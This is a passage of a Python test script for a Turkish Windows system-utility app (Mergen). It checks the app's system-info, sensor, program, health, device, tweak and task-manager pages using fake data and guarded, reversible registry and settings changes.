check("palet: Türkçe büyük harf", NAV.search(_pi, "İNTERNET")[0]["key"] == "network")
_pal = w.open_palette()
_pal.edit.setText("başlangıç")
app.processEvents()
check("palet: liste süzülür", _pal.list.count() >= 1)
_it = next(_pal.list.item(i) for i in range(_pal.list.count())
           if _pal.list.item(i).data(0x0100).get("tab") == "startup")
_pal._activate(_it)
app.processEvents()
check("palet: seçilen sekme açılır", w.current == "programs" and w.pages["programs"].current == "startup"
      and not _pal.isVisible())
# Genel bakış
_hp = w.pages["home"]
_hp.reload()
check("Genel bakış: check-up yokken not", _hp.score.text() == "—" and _hp.findings.count() == 0)
os.makedirs(os.path.join(os.environ["MERGEN_DATA_DIR"], "cache"), exist_ok=True)
with open(os.path.join(os.environ["MERGEN_DATA_DIR"], "cache", "checkup.json"), "w", encoding="utf-8") as f:
    json.dump({"score": 71, "time": time.time(), "findings": [
        {"id": "a", "sev": "crit", "area": "security", "title": "Defender kapalı", "detail": "x", "page": "doctor",
         "tab": "security"}, {"id": "b", "sev": "ok", "area": "x", "title": "iyi", "detail": ""}]}, f)
_hp.reload()
check("Genel bakış: puan ve bulgu", _hp.score.text() == "71" and _hp.findings.count() == 1)
_hp._open("doctor", "security")
check("Genel bakış: bulgudan sayfaya (eski adres yönlendirilir)", w.current == "security" and w.pages["security"].current == "security")
w.pages["doctor"].show_tab("upgrade")
os.remove(os.path.join(os.environ["MERGEN_DATA_DIR"], "cache", "checkup.json"))
w.show_page("programs")
dp = w.pages["device"]
for _ in range(100):
    app.processEvents()
    if not dp._busy and dp._power is not None:
        break
    time.sleep(0.05)
check("cihaz sekmesi: güç planı seçili", dp.cb_plan.currentIndex() >= 0)
check("cihaz sekmesi gizliyken okumaz", not dp.timer.isActive())
w.show_page("system")
w.search.setText("intel")
check("arama sekmeye gider", w.pages["system"].filter_text == "intel")
w.show_page("programs")
check("arama sekme başına", w.search.text() == "" and w.pages["programs"].filter_text == "")
w.show_page("system")
check("arama geri gelir", w.search.text() == "intel")

sp = w.pages["system"]
deadline = time.time() + 60
while sp._running and time.time() < deadline:      # arka plan okuması bitsin (arayüz donmadan)
    app.processEvents()
    time.sleep(0.02)
check("sistem sekmesi doldu", not sp._running and sp.cards["cpu"].data is not None)
check("önbellek yazıldı", os.path.exists(os.path.join(os.environ["MERGEN_DATA_DIR"], "cache", "system.json")))
w.search.setText("")
app.processEvents()
check("kişisel bilgiler varsayılan gizli", sp.show_personal is False and any(
    v.hidden() for v in sp.cards["general"].values))
w.search.setText("Yonga seti")
app.processEvents()
check("arama: yalnızca eşleşen kart", sp.cards["board"].wanted and not sp.cards["memory"].wanted)
w.search.setText("bulunamayacak-metin-xyz")
app.processEvents()
check("arama: eşleşme yoksa not", not sp.no_match.isHidden())
w.search.setText("")
from PyQt6.QtGui import QGuiApplication  # noqa: E402
serial = next(r["v"] for r in sp.cards["general"].data["rows"] if r["k"] == "lbl_serial")
sp.cards["general"].copy()
clip = QGuiApplication.clipboard().text()
check("kopyala: gizliyken seri panoya gitmez", "Bilgisayar adı" in clip and (not serial or serial not in clip))
sp.toggle_personal()
check("göz düğmesi hepsini gösterir", not any(v.hidden() for v in sp.cards["general"].values)
      and prefs.get("system_show_personal") is True)
sp.toggle_personal()
# tek tip köşeler: tik / ok resmi üretilir; yuvarlak denetimde köşe yüksekliğin yarısını aşmaz (Qt aşarsa kare çizer)
_ss = T.stylesheet()
_imgs = [x.split(")")[0] for x in _ss.split("image: url(")[1:]]
check("tema: onay tiki ve açılır liste oku", len(_imgs) >= 2 and all(os.path.exists(x) for x in _imgs))
check("tema: köşe ölçüleri", T.R_CTRL == 4 and T.R_BIG == 4 and T.R_CARD == 8 and "QPushButton#Chip {{" not in _ss
      and "border-radius: 4px; padding: 0px 11px; min-height: 30px" in _ss)
# özet, kapalı kartlar, bölüm atlama
from mergen.collect import sysummary  # noqa: E402
check("özet: işlemci adı kısalır", sysummary.cpu_short("11th Gen Intel(R) Core(TM) i5-11400H @ 2.70GHz")
      == "Intel Core i5-11400H" and sysummary.cpu_short("AMD Ryzen 7 5800H with Radeon Graphics")
      == "AMD Ryzen 7 5800H with Radeon Graphics")
_tiles = {x["id"]: x for x in sysummary.summary(sp.data, tr_, {"uptime_s": 90061,
                                                           "disk": {"mount": "C:", "free": 2 ** 30, "total": 2 ** 32}})}
check("özet: kutucuklar", {"pc", "cpu", "memory", "windows", "disk", "uptime"} <= set(_tiles)
      and _tiles["uptime"]["value"] == "1 gün 1 sa 1 dk" and "1 GB" in _tiles["disk"]["value"])
check("özet: veri yokken boş, çökmez", sysummary.summary({}, tr_, {}) == [] and sysummary.summary(None, tr_) == [])
check("özet kartı görünür", not sp.summary.isHidden() and len(sp.summary._items) >= 4)
_gc = sp.cards["general"]
from mergen.pages import system as SYSP  # noqa: E402
check("bölümler kutucuk olarak kapalı başlar", not _gc.expanded and _gc.isHidden() and not sp.tiles["general"].isHidden()
      and sp.tiles["memory"].sub._full not in ("", "—"))
check("kutucuk özeti: kişisel bilgi yok", SYSP.headline("general", {"rows": [
    {"k": "lbl_computer_name", "v": "GIZLI-PC", "s": "r"}, {"k": "lbl_model", "v": "X1"}]}) == "X1"
      and SYSP.headline("gpu", {"groups": [{"title": "A"}, {"title": "B"}]}) == "A  +1" and SYSP.headline("cpu", {}) == "")
sp.jump("general")
app.processEvents()
check("kutucuğa tıklayınca kart açılır", _gc.expanded and "general" in prefs.get("system_expanded") and not _gc.isHidden()
      and sp.tiles["general"].property("open") and all(not _l.isHidden() for _b in _gc.blocks for _l, _v in _b[2]))
_gc.set_expanded(False)
app.processEvents()
check("kart kapanınca gizlenir", _gc.isHidden() and "general" not in prefs.get("system_expanded"))
w.search.setText("Seri")
app.processEvents()
check("arama: kutucuklar gizli, eşleşen satır görünür", any(not _l.isHidden() for _b in _gc.blocks for _l, _v in _b[2]
                                                         if "Seri" in _l.text()) and not _gc.isHidden()
      and sp.tiles["general"].isHidden() and sp.summary.isHidden())
w.search.setText("")
app.processEvents()
check("arama bitince kart yine kapalı", _gc.isHidden() and not sp.tiles["general"].isHidden())
sp.toggle_all()
check("tümünü aç", all(c.expanded for c in sp.cards.values() if c.data is not None))
sp.toggle_all()
check("tümünü kapat", not prefs.get("system_expanded") and not _gc.expanded)

# Sensör servisi: sahte ölçümlerle min / maks / ort, uyarı, CSV
from mergen import sensor_service  # noqa: E402
from mergen.pages.sensors import fmt as sfmt  # noqa: E402
svc = sensor_service.service()
svc.alert.disconnect()                       # testte bildirim gösterme
alerts = []
svc.alert.connect(lambda n, v: alerts.append((n, v)))
prefs.set("sensors_alert", True)
prefs.set("sensors_alert_temp", 80)
prefs.set("sensors_alert_secs", 0)
prefs.set("sensors_csv", True)


def fake_msg(tval, tt):
    return {"type": "sensors", "t": tt, "hardware": [
        {"id": "/cpu/0", "name": "Test CPU", "type": "Cpu", "parent": None, "sensors": [
            {"id": "/cpu/0/temperature/0", "name": "Package", "type": "Temperature", "index": 0, "value": tval},
            {"id": "/cpu/0/load/0", "name": "Total", "type": "Load", "index": 0, "value": None}]}]}


for i, v in enumerate((60.0, 70.0, 85.0)):
    svc._on_sensors(fake_msg(v, 1_700_000_000 + i))
mn, mx, avg = svc.stat("/cpu/0/temperature/0")
check("sensör: en düşük / en yüksek / ortalama", (mn, mx, round(avg, 1)) == (60.0, 85.0, 71.7)
      and svc.stat("/cpu/0/load/0") == (None, None, None))
check("sensör: eşik aşılınca uyarı (bir kez)", len(alerts) == 1 and alerts[0][1] == 85.0)
svc._on_sensors(fake_msg(90.0, 1_700_000_010))
check("sensör: aynı sensöre 5 dk içinde ikinci uyarı yok", len(alerts) == 1)
svc._close_csv()
logs = os.listdir(sensor_service.LOG_DIR)
rows_csv = open(os.path.join(sensor_service.LOG_DIR, logs[0]), encoding="utf-8-sig").read().splitlines()
check("sensör: CSV kaydı", len(logs) == 1 and "Test CPU / Package [°C]" in rows_csv[0] and len(rows_csv) == 5)
svc.reset()
check("sensör: sıfırla", svc.stat("/cpu/0/temperature/0") == (None, None, None))
prefs.set("sensors_alert", False)
prefs.set("sensors_csv", False)
check("sensör biçimi", sfmt(51.0, "Temperature") == "51,0 °C" and sfmt(3.1, "Load") == "%3,1"
      and sfmt(1234, "Fan") == "1234 RPM" and sfmt(None, "Power") == "—")

if helper_client.helper_path():
    got = []
    svc.c.sensors.connect(lambda m: got.append(m))
    w.show_page("sensors")
    deadline = time.time() + 20
    while len(got) < 2 and time.time() < deadline:
        app.processEvents()
        time.sleep(0.05)
    sp_ = w.pages["sensors"]
    app.processEvents()
    check("yardımcı: kanal + canlı sensörler (yükseltilmeden)", len(got) >= 2 and svc.c.last_info is not None
          and svc.c.last_info.get("version"))
    check("sensörler sekmesi doldu", len(sp_.items) > 0 and sp_.model.rowCount() > 0)
    check("sınırlı modda açıklama görünür", svc.c.last_info.get("admin") or not sp_.banner.isHidden())
    w.search.setText("bulunamayacak-sensor-xyz")
    app.processEvents()
    check("sensör araması", sp_.proxy.rowCount() == 0)
    w.search.setText("")
    w.show_page("system")
    app.processEvents()
    check("gizli sekmede abonelik biter", not svc.c._want)
else:
    print("  (yardımcı derlenmemiş: canlı kanal testi atlandı)")

from mergen.pages.devices import RowRole as RowRole_  # noqa: E402
# Programlar sekmesi: her alt sekme arka planda dolar, arama süzer (işlem menüleri çalıştırılmaz)
w.show_page("programs")
pg = w.pages["programs"]
for key in ("programs", "startup", "services", "paths"):
    pg.show_tab(key)
    tab = pg.tab(key)
    deadline = time.time() + 30
    while not tab.loaded and time.time() < deadline:
        app.processEvents()
        time.sleep(0.03)
    check(f"alt sekme doldu: {key}", tab.loaded and len(tab.table.rows()) > 0)
    from PyQt6.QtWidgets import QMenu  # noqa: E402
    ok_menu = True
    for r in tab.table.rows()[:40]:          # menü kurulur, hiçbir eylem tetiklenmez
        mm = QMenu()
        try:
            tab.menu(mm, r)
        except Exception as e:
            ok_menu = False
            print("     ", key, r.get("id"), repr(e))
            break
    check(f"sağ tık menüsü kurulur: {key}", ok_menu)
# Güncellemeler alt sekmesi: winget çıktısı ayrıştırılır; sekme sahte listeyle (ağ yok, hiçbir şey kurulmaz)
from mergen.collect import updates as UPD  # noqa: E402
_wg = ("   - \r   \\ \r\n"
       "Name                 Id                    Version   Available Source\r\n"
       "----------------------------------------------------------------------\r\n"
       "OBS Studio           OBSProject.OBSStudio  30.1      31.0      winget\r\n"
       "Uzun Bir Program Adı… Some.Long.Id         1.0       1.2       winget\r\n"
       "\r\n2 upgrades available.\r\n")
_up = UPD.parse_upgrades(_wg)
check("winget güncelleme çıktısı ayrıştırılır", [u["id"] for u in _up] == ["OBSProject.OBSStudio", "Some.Long.Id"]
      and _up[0]["available"] == "31.0" and _up[1]["name"] == "Uzun Bir Program Adı")
check("sürüm karşılaştırma", UPD.newer("0.10", "0.9") and not UPD.newer("0.3", "0.3") and UPD.newer("1.0", "0.3"))
_real_list = UPD.list_upgrades
UPD.list_upgrades = lambda timeout=180: (_up, "")
pg.show_tab("updates")
ut = pg.tab("updates")
deadline = time.time() + 10
while not ut.loaded and time.time() < deadline:
    app.processEvents()
    time.sleep(0.03)
UPD.list_upgrades = _real_list
check("güncellemeler sekmesi dolar", ut.loaded and len(ut.table.rows()) == 2 and ut.btn_all.isEnabled()
      and pg.chips["updates"].text().endswith("2"))
# Sağlık: olay sınıflama, döküm başlığı, günlük geçmiş (geçici dosya), sayfa (salt okunur)
from mergen.collect import health as HL  # noqa: E402
check("mavi ekran olayı", HL.classify("Microsoft-Windows-WER-SystemErrorReporting", 1001, 2,
                                      {"param1": "0x00000116 (0xffff, 0x0)"}, "")[:3:2] == ("bsod", 0x116)
      and "VIDEO_TDR_FAILURE" in HL.classify("Microsoft-Windows-WER-SystemErrorReporting", 1001, 2,
                                             {"param1": "0x00000116"}, "")[1])
check("güç düğmesi kapanması", HL.classify("Microsoft-Windows-Kernel-Power", 41, 1,
                                           {"BugcheckCode": "0", "PowerButtonTimestamp": "1337"}, "")[1]
      == "power_button")
check("WHEA ölümcül / düzeltilen", HL.classify("Microsoft-Windows-WHEA-Logger", 18, 2, {}, "")[0] == "whea_fatal"
      and HL.classify("Microsoft-Windows-WHEA-Logger", 17, 3, {}, "Component: PCI Express Endpoint")
      == ("whea", "PCI Express Endpoint", None))
check("bilgi düzeyi disk olayı atlanır", HL.classify("Microsoft-Windows-Ntfs", 98, 4, {}, "healthy") is None
      and HL.classify("Some-Provider", 1, 2, {}, "") is None)
import struct as _st  # noqa: E402
_dmp = os.path.join(TMP, "Mini.dmp")
with open(_dmp, "wb") as f:
    f.write(b"PAGEDU64" + bytes(0x30) + _st.pack("<I4x4Q", 0x9F, 3, 4, 5, 6) + bytes(64))
check("döküm başlığından hata kodu", HL.dump_bugcheck(_dmp) == (0x9F, [3, 4, 5, 6]))
_hp = os.path.join(TMP, "health-history.json")
import datetime as _dt  # noqa: E402
import re  # noqa: E402
_d0 = _dt.date.today() - _dt.timedelta(days=40)
for i, hv in enumerate((90.0, 89.0, 82.0)):
    HL.record(snap={"battery:BAT": {"name": "BAT", "health": hv}, "disk:X": {"name": "X", "health": "healthy"}},
              path=_hp, today=(_d0 + _dt.timedelta(days=i * 20)).isoformat())
_tr = {r["id"]: r for r in HL.trends(HL.load_history(_hp))}
check("sağlık geçmişi: pil düşüşü uyarısı", _tr["battery:BAT"]["alert"] == "battery_drop"
      and _tr["battery:BAT"]["first"] == 90.0 and _tr["disk:X"]["alert"] == "")
check("SMART özeti", HL.smart_from_sensors({"hardware": [{"type": "Storage", "name": "SSD", "sensors": [
    {"name": "Remaining Life", "value": 97}, {"name": "Power On Hours", "value": 1234}]}]})
      == {"smart:SSD": {"life": 97.0, "hours": 1234.0, "name": "SSD"}})
w.show_page("health")
hp = w.pages["health"]
for key in ("events", "dumps", "trend"):
    hp.show_tab(key)
    tab = hp.tab(key)
    deadline = time.time() + 30
    while not tab.loaded and time.time() < deadline:
        app.processEvents()
        time.sleep(0.03)
    check(f"sağlık alt sekmesi doldu: {key}", tab.loaded)
check("sağlık olayları okunur", isinstance(hp.tab("events").table.rows(), list))
w.show_page("programs")
pg.show_tab("programs")
first = pg.tab("programs").table.rows()[0]["name"]
w.search.setText(first)
app.processEvents()
pt = pg.tab("programs")
check("programlarda arama", 0 < pt.table.visible_count() < len(pt.table.rows()))
w.search.setText("")
pg.show_tab("services")
check("alt sekme hatırlanır", prefs.get("programs_tab") == "services")
# Aygıtlar sekmesi (Aygıt Yöneticisi): ağaç dolar, sorunlu süzgeci, ayrıntı paneli ve sürücü bağlantıları (açılmaz)
w.show_page("devices")
dp = w.pages["devices"]
deadline = time.time() + 30
while not dp.loaded and time.time() < deadline:
    app.processEvents()
    time.sleep(0.03)
check("aygıt ağacı doldu", dp.loaded and dp.model.rowCount() > 5 and dp.proxy.rowCount() > 5)
_first_cls = dp.proxy.index(0, 0)
_dev = dp.proxy.index(0, 0, _first_cls)
dp.view.setCurrentIndex(_dev)
app.processEvents()
check("aygıt ayrıntısı gösterilir", dp.dlay.count() > 4 and dp._links(_dev.data(RowRole_)) is not None)
dp.cb_problems.setChecked(True)
_vis = sum(dp.proxy.rowCount(dp.proxy.index(i, 0)) for i in range(dp.proxy.rowCount()))
_bad = sum(1 for r in dp.rows if (r.get("problem") or r.get("no_driver")) and (r.get("present") or dp.cb_hidden.isChecked()))
check("yalnızca sorunlu aygıtlar", _vis == _bad)
dp.cb_problems.setChecked(False)
# Windows ayarları sekmesi: alt sekmeler dolar, hiçbir şey seçili gelmez, önizleme açılmadan hiçbir şey uygulanmaz
from mergen.pages import tweaks as twp  # noqa: E402
prefs.set("tweaks_tab", "updates")
w.show_page("tweaks")
tp = w.pages["tweaks"]
for _k in ("tweaks", "prefs", "appx", "updates", "fixes", "dns"):
    _tab = tp.tab(_k)
    _tab.loaded = True              # arka plan yüklemesi yerine eşzamanlı doldur (yarış olmasın)
    tp.show_tab(_k)
    _tab.fill(_tab.collect())
    app.processEvents()
_tt = tp.tab("tweaks")
check("ayarlar listesi doldu", len(twp._leaves(_tt.tree)) > 30)
check("hiçbir ayar varsayılan seçili değil", all(not twp._checked(tp.tab(k).tree)
                                                 for k in ("tweaks", "appx", "fixes")))
check("tercih anahtarları doldu", tp.tab("prefs").tree.topLevelItemCount() >= 5
      and len(twp._leaves(tp.tab("prefs").tree)) > 30)
check("tercih görsel önizlemesi çizilir", not tp.tab("prefs").pv_visual.grab().isNull())
_ic_tab = tp.tab("icons")
_ic_tab.loaded = True
tp.show_tab("icons")
_ic_tab.fill(_ic_tab.collect())
app.processEvents()
check("simgeler alt sekmesi açılır", _ic_tab.loaded)
from mergen.winutil import extra as wu_extra, icons as wu_icons  # noqa: E402
_prev_red = wu.redirect
wu.redirect = r"Software\mergen-test-extra"
try:
    _r_bin = wu.apply(["MergenNoShortcutSuffix"])
    check("gizli özellik (Binary): uygulanır", _r_bin["ok"] and wu.state("MergenNoShortcutSuffix") is True)
    _r_bin_u = wu.undo(["MergenNoShortcutSuffix"])
    check("gizli özellik (Binary): geri alınır", _r_bin_u["ok"] and wu.state("MergenNoShortcutSuffix") is False)
finally:
    wu.redirect = _prev_red
    try:
        import winreg as _wr
        def _rm_reg(sub):
            try:
                with _wr.OpenKey(_wr.HKEY_CURRENT_USER, sub, 0, _wr.KEY_ALL_ACCESS) as k:
                    while True:
                        try:
                            _rm_reg(sub + "\\" + _wr.EnumKey(k, 0))
                        except OSError:
                            break
                _wr.DeleteKey(_wr.HKEY_CURRENT_USER, sub)
            except OSError:
                pass
        _rm_reg(r"Software\mergen-test-extra")
    except Exception:
        pass
check("şeffaf kısayol oku ico üretilir", os.path.isfile(wu_extra.ensure_blank_ico()))
_ic_dir = os.path.join(TMP, "icon_test_folder")
os.makedirs(_ic_dir, exist_ok=True)
_ic_png = os.path.join(TMP, "icon_sample.png")
from PyQt6.QtGui import QColor as _QColor, QImage as _QImage  # noqa: E402
_im = _QImage(32, 32, _QImage.Format.Format_ARGB32)
_im.fill(_QColor("#c4c4c4"))
_im.save(_ic_png, "PNG")
_used_ico = wu_icons.set_item_icon(_ic_dir, _ic_png, notify=False)
check("simge değiştirici: PNG→ICO + klasör simgesi", os.path.isfile(_used_ico)
      and os.path.abspath(wu_icons.read_folder_icon(_ic_dir)[0]) == os.path.abspath(_used_ico))
wu_icons.restore_item_icon(_ic_dir, notify=False)
check("simge değiştirici: orijinale döner", wu_icons.read_folder_icon(_ic_dir) == ("", 0))
check("güncelleme kipi gösterilir", bool(tp.tab("updates").current.text()))
check("özellikler listesi", tp.tab("fixes").tree.topLevelItemCount() >= 5)
_tt.preset.setCurrentIndex(_tt.preset.findText(i18n.t("tw_preset", name="Minimal")))
_tt._preset(_tt.preset.currentIndex())
check("ön ayar yalnızca işaretler", set(twp._checked(_tt.tree)) <= set(wu.presets()["Minimal"]) and twp._checked(_tt.tree))
_shown = []
_orig_exec = twp.PreviewDialog.exec
twp.PreviewDialog.exec = lambda self: _shown.append(self.windowTitle()) or 0      # vazgeç
_orig_apply = wu.apply
wu.apply = lambda *a, **k: (_ for _ in ()).throw(AssertionError("uygulanmamalı"))
_tt.apply()
app.processEvents()
check("uygula önce önizleme gösterir, vazgeçince değişmez", _shown and not tp.busy)
twp.PreviewDialog.exec = _orig_exec
wu.apply = _orig_apply
_tt.clear()
check("seçim temizlenir", not twp._checked(_tt.tree))
tp.set_filter("telemetry")
check("arama ayarları süzer", 0 < sum(not i.isHidden() for i in twp._leaves(_tt.tree)) < 5)
tp.set_filter("")
w.show_page("programs")
pg.show_tab("sizes")
st = pg.tab("sizes")
st.set_root(sz_root)
deadline = time.time() + 10
while st.loading and time.time() < deadline:
    app.processEvents()
    time.sleep(0.03)
check("klasör boyutları sekmesi", len(st.table.rows()) == 2)
pg.show_tab("programs")

# Görev yöneticisi: model / süzgeç (sahte satırlar) + canlı veri
from mergen.pages.processes import ProcModel, ProcProxy  # noqa: E402
fake = [
    {"key": "10:1", "pid": 10, "ppid": 4, "name": "uygulama.exe", "exe": r"C:\x\uygulama.exe", "start": 1,
     "cpu": 5.0, "mem": 1 << 20, "disk": 0.0, "gpu": 0.0, "group": "apps"},
    {"key": "11:2", "pid": 11, "ppid": 10, "name": "yardimci.exe", "exe": None, "start": 2,
     "cpu": 1.0, "mem": 1 << 19, "disk": 0.0, "gpu": 0.0, "group": "background"},
    {"key": "12:3", "pid": 12, "ppid": 999, "name": "svchost.exe", "exe": None, "start": 3,
     "cpu": 0.0, "mem": 1 << 18, "disk": 0.0, "gpu": 0.0, "group": "windows"},
]
pm = ProcModel()
pm.grouped, pm.tree = True, True
pm.set_rows(fake)
check("süreç modeli: 3 grup", pm.rowCount() == 3 and pm.data(pm.index(0, 0)).startswith("Uygulamalar"))
apps = pm.index(0, 0)
check("süreç modeli: ağaçta çocuk üst sürecin altında",
      pm.rowCount(apps) == 1 and pm.rowCount(pm.index(0, 0, apps)) == 1)
pm.tree = False
pm.relayout()
check("süreç modeli: ağaç kapalıyken düz", pm.rowCount(pm.index(1, 0)) == 1)
pm.grouped = False
pm.relayout()
check("süreç modeli: grupsuz", pm.rowCount() == 3)
px = ProcProxy()
px.setSourceModel(pm)
px.set_text("svchost")
check("süreç süzgeci", px.rowCount() == 1)
pm.set_rows([dict(r, cpu=50.0) for r in fake])
check("süreç modeli: yerinde güncelleme", pm.row_for(pm.index(0, 0))["cpu"] == 50.0)

from mergen.monitor import monitor  # noqa: E402
w.show_page("processes")
pp = w.pages["processes"]
deadline = time.time() + 20
while pp.model.rowCount() == 0 and time.time() < deadline:
    app.processEvents()
    time.sleep(0.05)
check("görev yöneticisi doldu", pp.model.rowCount() == 3 and len(pp.model.rows) > 20)
w.search.setText(os.path.basename(sys.executable))
app.processEvents()
check("görev yöneticisi araması", 0 < pp.proxy.rowCount() <= 3)
w.search.setText("")
w.show_page("performance")
pf = w.pages["performance"]
deadline = time.time() + 10
while not pf.tiles and time.time() < deadline:
    app.processEvents()
    time.sleep(0.05)
check("performans kutucukları", "cpu" in pf.tiles and "mem" in pf.tiles)
_opened = []
for k in list(pf.tiles):          # sensör kutucukları (sıcaklık / fan / güç) veri gelince belirir: anlık liste
    pf.select(k)
    _opened.append(pf.detail.key == k or k not in pf.tiles)
    app.processEvents()
check("performans: her kaynak ayrıntısı açılır", all(_opened) and len(_opened) >= 3)
pf.select("cpu")
pf.toggle_cores()
app.processEvents()
check("performans: çekirdek başına grafik", len(pf.detail.graph_widgets) == len(monitor().last["cpu"]["cores"]))
pf.toggle_cores()
pf.set_window(300)
check("performans: geçmiş süresi kaydedilir", prefs.get("perf_window") == 300)
check("performans: özet kutucuğu ve ayrıntısı", "overview" in pf.tiles
      and (pf.select("overview"), app.processEvents(), pf.detail.key == "overview")[2]
      and len(pf.detail.graph_widgets) >= 2)
pf.set_window(3600)
app.processEvents()
check("performans: 1 saatlik pencere çizilir", pf.detail.graph_widgets[0].window == 3600
      and not pf.detail.graph_widgets[0].grab().isNull())
pf.set_window(60)
pf.set_opt("perf_overview", False)
check("performans: özet kapatılabilir", "overview" not in pf.tiles and pf.selected != "overview")
pf.set_opt("perf_overview", True)
pf.on_hidden()
check("performans: gizlenince sensör aboneliği biter", pf._sens is None or "perf" not in pf._sens._consumers)
check("performans: süreç özeti örnekte", monitor().last and "top" in monitor().last
      and set(monitor().last["top"]) == {"cpu", "mem", "disk"})
from mergen.collect import hints as hints_  # noqa: E402


def _fake_sample(cpu, cores, mem=40, disk=5, gpu=10):
    return {"t": 0, "cpu": {"util": cpu, "cores": cores, "mhz": 3000, "base_mhz": 2700},
            "mem": {"util": mem, "commit": 1, "commit_limit": 10},
            "disks": [{"id": "0", "letters": "C:", "active": disk, "resp_ms": 1}],
            "gpus": [{"luid": "1", "name": "GPU", "util": gpu, "ded_used": 1, "ded_total": 10}],
            "top": {"cpu": [("oyun.exe", 1, 50.0)], "mem": [("tarayici.exe", 2, 1e9)], "disk": []}}


_hk = lambda h: [k for k, _kw, _l in h]  # noqa: E731
check("ipuçları: boşta sorun yok", hints_.hints([_fake_sample(5, [5, 5])] * 30) == [])
check("ipuçları: tek çekirdek sınırı", _hk(hints_.hints([_fake_sample(30, [99, 1, 1, 1])] * 30)) == ["hint_single_thread"])
check("ipuçları: CPU / bellek / disk / GPU",
      set(_hk(hints_.hints([_fake_sample(95, [95, 95], mem=95, disk=99, gpu=99)] * 30)))
      == {"hint_cpu_high", "hint_mem_high", "hint_disk_busy", "hint_gpu_bound"}
      and hints_.hints([_fake_sample(95, [95, 95])] * 30)[0][1]["p"] == "oyun.exe")
check("ipuçları: sıcaklık", _hk(hints_.hints([_fake_sample(5, [5])] * 30, {"cpu": 99})) == ["hint_cpu_hot"])
from mergen import sensor_service as ss_  # noqa: E402
_pk = ss_.pick({"hardware": [
    {"id": "/vendor/clevo", "name": "Clevo EC", "type": "EmbeddedController", "sensors": [
        {"id": "e1", "name": "CPU", "type": "Temperature", "value": 60.0},
        {"id": "e2", "name": "GPU", "type": "Temperature", "value": 50.0},
        {"id": "e3", "name": "CPU fan", "type": "Fan", "value": 3000.0}]},
    {"id": "/intelcpu/0", "name": "Intel", "type": "Cpu", "sensors": [
        {"id": "c0", "name": "CPU Package", "type": "Temperature", "value": 70.0},
        {"id": "c2", "name": "CPU Core #2", "type": "Temperature", "value": 66.0},
        {"id": "c1", "name": "CPU Core #1", "type": "Temperature", "value": 65.0},
        {"id": "p0", "name": "CPU Package", "type": "Power", "value": 0.0}]}]})
check("sensör seçimi: paket sıcaklığı EC'ye tercih edilir, sıfır güç gizlenir, çekirdek sırası",
      _pk["temp"] == [("c0", "CPU"), ("e2", "GPU")] and _pk["power"] == [] and _pk["core_temp"] == ["c1", "c2"]
      and _pk["fan"] == [("e3", "CPU")])
w.show_page("system")

# Cihazlar: toplayıcılar yalnızca okur (ses düzeyi / fare hızı testte ASLA değiştirilmez)
print("cihazlar")
from mergen.collect import audio as au, brands as br, inputs as inp, ports as po, wifi as wf  # noqa: E402
check("marka: kimlikten", br.detect(None, [r"USB\VID_046D&PID_C34A\x"]) == "logitech"
      and br.vid_of(r"PCI\VEN_10DE&DEV_25A0") == "10DE")
check("marka: addan (HyperX, HP'den önce)", br.detect("HyperX Cloud") == "hyperx" and br.detect("HP Smart Tank") == "hp")
check("marka: sürücü sayfası / arama (Bing yok)", br.driver_url("nvidia").startswith("https://www.nvidia.com/")
      and "google.com" in br.driver_url(None, "Bilinmeyen Aygıt")
      and "bing.com" not in br.driver_url(None, "x"))
check("marka: ürünle üretici sitesinde arama, genel adla değil",
      br.driver_url("logitech", "G502 HERO").endswith("query=G502%20HERO")
      and "query=" not in br.driver_url("logitech", "USB Input Device"))
check("marka: sınıfa özel sayfa", "semiconductor.samsung.com" in br.driver_url("samsung", "SSD 980", "DiskDrive"))
check("marka: Monster / Clevo dizüstü", br.detect("ABRA A5 V17.2", (), None) == "monster"
      and "monsternotebook" in br.driver_url("monster"))
from mergen import actions  # noqa: E402
from mergen.collect import drivers as drv_  # noqa: E402
_lk = drv_.links({"device": "NVIDIA GeForce RTX 3050 Ti Laptop GPU", "class": "Display",
                  "hwids": [r"PCI\VEN_10DE&DEV_25A0&SUBSYS_00000000"]}, "ABRA A5 V17.2", "monster")
check("sürücü bağlantıları: yonga üreticisi → OEM → katalog", [k for k, _kw, _u in _lk]
      == ["drv_link_vendor", "drv_link_oem", "drv_link_catalog"] and "nvidia.com" in _lk[0][2]
      and "monsternotebook" in _lk[1][2] and "VEN_10DE%26DEV_25A0" in _lk[2][2])
_lk = drv_.links({"device": "HID-compliant mouse", "manufacturer": "Microsoft", "hwids": [r"HID\VID_ABCD&PID_0001"]})
check("sürücü bağlantıları: genel Windows aygıtı Microsoft'a eşlenmez", [k for k, _kw, _u in _lk] == ["drv_link_catalog"])
check("varsayılan tarayıcı komutu ayrıştırılır", actions._split_command(
      '"C:\\Windows\\System32\\cmd.exe" --single-argument %1', "https://a.b/?x=1&y=2")
      == ["C:\\Windows\\System32\\cmd.exe", "--single-argument", "https://a.b/?x=1&y=2"]
      and actions._split_command('"C:\\yok\\tarayici.exe" %1', "https://a") is None)
check("marka yazılımı kurulu mu", br.software_installed("logitech", ["Logitech G HUB"]) is True
      and br.software_installed("jbl", []) is None)
check("kanal düzeni adı", au.layout_name(2, 3) == "Stereo" and "7.1" in au.layout_name(8, 0x63F))
eps_ = au.endpoints()
check("ses uç noktaları okunur", isinstance(eps_, list) and all({"id", "flow", "name"} <= set(e) for e in eps_))
check("Wi-Fi bilgisi okunur", isinstance(wf.info(), list) and wf.quality_text(-50) == "excellent")
check("giriş ayarları okunur", inp.mouse_speed() in range(1, 21) and set(inp.keyboard()) == {"delay", "speed"})
pc_ = po.collect([])
check("girişler toplanır", set(pc_) == {"ports", "groups", "source"} and all("kind" in x for x in pc_["ports"]))
from mergen.pages import desk as dk  # noqa: E402
from mergen.collect import bediz as bz  # noqa: E402
# sahte bediz durum dosyaları (geçici LOCALAPPDATA): taze A1 yazdırıyor, 2 saat önce yazılmış P1S
bz_dir = os.path.join(TMP, "bediz", "Widgets", "State")
os.makedirs(bz_dir, exist_ok=True)
now_ = time.time()
for serial_, model_, saved_, state_ in (("A1TEST0001", "A1", now_ - 30, "printing"),
                                        ("P1STEST002", "P1S", now_ - 7200, "idle")):
    with open(os.path.join(bz_dir, serial_ + ".json"), "w", encoding="utf-8") as f:
        json.dump({"v": 1, "savedAt": int(saved_), "serial": serial_, "name": "Test " + model_, "model": model_,
                   "url": f"bediz://printer/{serial_}", "link": "online", "state": state_, "progress": 40,
                   "updatedAt": int(now_ - 60), "endsAt": int(now_ + 3600), "remainingMinutes": 61,
                   "temps": [{"label": "Nozzle", "value": "220°", "target": "220°", "kind": "nozzle"}],
